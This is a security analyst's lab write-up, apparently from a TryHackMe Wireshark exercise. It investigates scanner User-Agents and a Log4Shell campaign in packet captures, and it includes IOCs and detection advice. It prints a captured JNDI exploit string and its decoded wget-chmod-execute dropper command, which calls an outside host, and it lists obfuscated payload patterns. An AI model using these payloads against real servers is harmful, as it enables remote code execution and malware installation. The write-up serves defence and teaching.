# Wireshark Traffic Analysis — HTTP User-Agent & JNDI Exploit Detection

| Field | Detail |
|---|---|
| **Platform** | TryHackMe — SOC Level 1 Path (Wireshark: Traffic Analysis) |
| **Tools** | Wireshark, CyberChef |
| **Data Source** | `user-agent.cap` and `http.pcapng` (lab captures) |
| **Threats** | Web scanning/fuzzing tools; Log4Shell (CVE-2021-44228) exploitation campaign |
| **MITRE ATT&CK** | T1595.002 Vulnerability Scanning · T1190 Exploit Public-Facing Application · T1059.004 Unix Shell · T1105 Ingress Tool Transfer |
| **Severity (assessed)** | High (exploitation attempted) — no evidence of successful compromise in the capture |

> Malicious IPs and URLs are defanged (`[.]`, `hxxp`) to prevent accidental clicks.

## 1. Executive Summary
Two captures were analyzed. In the first, HTTP User-Agent analysis exposed a host running **Nmap** and **Wfuzz** against an internal web server, plus a request carrying a **misspelled browser User-Agent** (`Mozlila/5.0`) typical of a script imitating a browser. In the second, a filter for JNDI strings revealed a **Log4Shell scanning campaign**: multiple internet hosts sent `${jndi:...}` payloads to `198.71.247.91` using the User-Agent header, URL-encoded request paths, and obfuscated variants. The earliest payload decoded to a command that would download and execute a shell script from a second server. **No traffic to that download server was found**, so there is no evidence the exploit succeeded within this capture.

## 2. Part 1 — Anomalous User-Agent Analysis (`user-agent.cap`)

### Method
1. Filtered for HTTP requests: `http.request`
2. Added the User-Agent header as a column (**right-click → Apply as Column**) and sorted it to group identical values.
3. Flagged tool signatures, malformed browser strings, and payloads inside the header.

### Findings
| Source | Destination | User-Agent | Assessment |
|---|---|---|---|
| `172.16.172.132` | `172.16.172.129` | `Nmap Scripting Engine` | Network/service scanning of the web server |
| `172.16.172.132` | `172.16.172.129` | `Wfuzz/2.4` | Web content fuzzing (brute-forcing paths) |
| `10.10.57.178` | `44.228.249[.]3` (`testphp.vulnweb[.]com`) | `Mozlila/5.0 (X11; Ubuntu; Linux x86_64; ...)` | Spoofed browser string — a single `GET /categories.php` request misspelled "Mozilla" while neighboring requests from the same host spelled it correctly, indicating an automated tool mixed with normal browsing |

**Analyst note:** `172.16.172.132` shows a clear recon-then-enumeration pattern — scanning with Nmap, then fuzzing web paths with Wfuzz against the same target.

![Anomalous User-Agents](./screenshots/01-useragent-anomalies.png)

## 3. Part 2 — Log4Shell (JNDI) Detection (`http.pcapng`)

### Method
1. Filtered for exploit strings:
   ```
   (frame contains "jndi") or (frame contains "Exploit")
   ```
2. Reviewed each matching request for source, delivery location, and obfuscation.
3. Followed the earliest request (**Follow → HTTP Stream**) to extract the full payload.
4. Decoded the Base64 command in CyberChef (**From Base64**).
5. Checked whether the target contacted the download server.

### Campaign overview
All matching requests targeted **`198.71.247[.]91`** from multiple external sources:

| Source | Payload delivery |
|---|---|
| `45.137.21[.]9` | `${jndi:ldap://...}` in the User-Agent of a `POST /` — earliest attempt in the capture |
| `161.35.155[.]230` | JNDI string in the User-Agent |
| `128.199.15[.]215` | JNDI in the User-Agent, then URL-encoded in the request path (`/$%7B...`) |
| `45.155.205[.]233` | **Obfuscated** payload (`${${::-j}...`) built to evade literal `jndi` matching |
| `20.71.156[.]146` | URL-encoded payload in the request path |
| `177.185.117[.]129`, `61.175.202[.]154` | `curl` User-Agent; payload carried elsewhere in the request |

![JNDI filter results](./screenshots/02-jndi-filter.png)

### Payload analysis (earliest attempt)
Payload extracted from the HTTP stream (defanged):
```
${jndi:ldap://45.137.21[.]9:1389/Basic/Command/Base64/d2dldCBodHRwOi8vNjIuMjEwLjEzMC4yNTAvbGguc2g7Y2htb2QgK3ggbGguc2g7Li9saC5zaA==}
```
Decoded Base64 command (defanged):
```bash
wget hxxp://62.210.130[.]250/lh.sh;chmod +x lh.sh;./lh.sh
```

| Step | Action |
|---|---|
| 1 | The JNDI string makes a vulnerable Log4j instance query the attacker's LDAP server at `45.137.21[.]9:1389` — the same IP that sent the request |
| 2 | The `/Basic/Command/Base64/` path follows the format of a public Log4Shell exploit toolkit, instructing the LDAP server to return the encoded command |
| 3 | The victim would download `lh.sh` from `62.210.130[.]250`, make it executable, and run it — a typical dropper pattern for installing malware |

![HTTP stream payload](./screenshots/03-http-stream-payload.png)
![CyberChef decode](./screenshots/04-cyberchef-decode.png)

### Was the exploit successful?
```
ip.addr == 62.210.130.250
```
**Result: 0 packets.** The target never connected to the download server, so there is no evidence in this capture that the payload executed.

![No callback to download server](./screenshots/05-no-callback-check.png)

## 4. Indicators of Compromise

| Type | Indicator | Context |
|---|---|---|
| IP | `45.137.21[.]9` | Exploit sender and LDAP callback server (port 1389) |
| IP | `62.210.130[.]250` | Hosts the second-stage script |
| URL | `hxxp://62.210.130[.]250/lh.sh` | Second-stage dropper |
| IPs | `161.35.155[.]230`, `128.199.15[.]215`, `45.155.205[.]233`, `20.71.156[.]146`, `177.185.117[.]129`, `61.175.202[.]154` | Additional Log4Shell scanning sources |
| IP | `172.16.172.132` | Internal host running Nmap and Wfuzz |
| String | `${jndi:` and obfuscated forms such as `${${::-j}` | Log4Shell payload patterns |
| User-Agent | `Nmap Scripting Engine`, `Wfuzz/2.4`, `Mozlila/5.0` | Tool and spoofed User-Agents |

## 5. Response & Detection Recommendations
1. **Contain:** Block all listed external IPs and the `62.210.130[.]250` download host at the firewall and proxy.
2. **Verify:** Confirm the Log4j version on `198.71.247[.]91` and patch to 2.17.1 or later. Review its application logs and any outbound LDAP (port 1389/389) or RMI traffic during the attack window.
3. **Detect beyond the User-Agent:** Payloads arrived in headers, URL paths, and obfuscated forms, so SIEM/IDS rules must inspect all request fields and match obfuscation patterns (for example `${${`, `${lower:`, `%24%7B`), not just the literal `jndi`.
4. **Internal follow-up:** Investigate why `172.16.172.132` was running Nmap and Wfuzz against an internal server — authorized testing or a compromised/insider host.
5. **Alerting:** Add alerts for known scanner User-Agents and outbound connections from web servers to unfamiliar IPs.

## 6. Lessons Learned
- Sorting one header field quickly separates automated tools from real browser traffic.
- Attackers hide payloads in any field an application logs, and obfuscate them — detection must be broader than one keyword in one header.
- Decoding the payload revealed the full attack chain and a second IOC that was not visible in the original request.
- Checking for a callback turns "exploit attempted" into a defensible conclusion about whether a compromise occurred.

[← Back to investigations](../README.md)
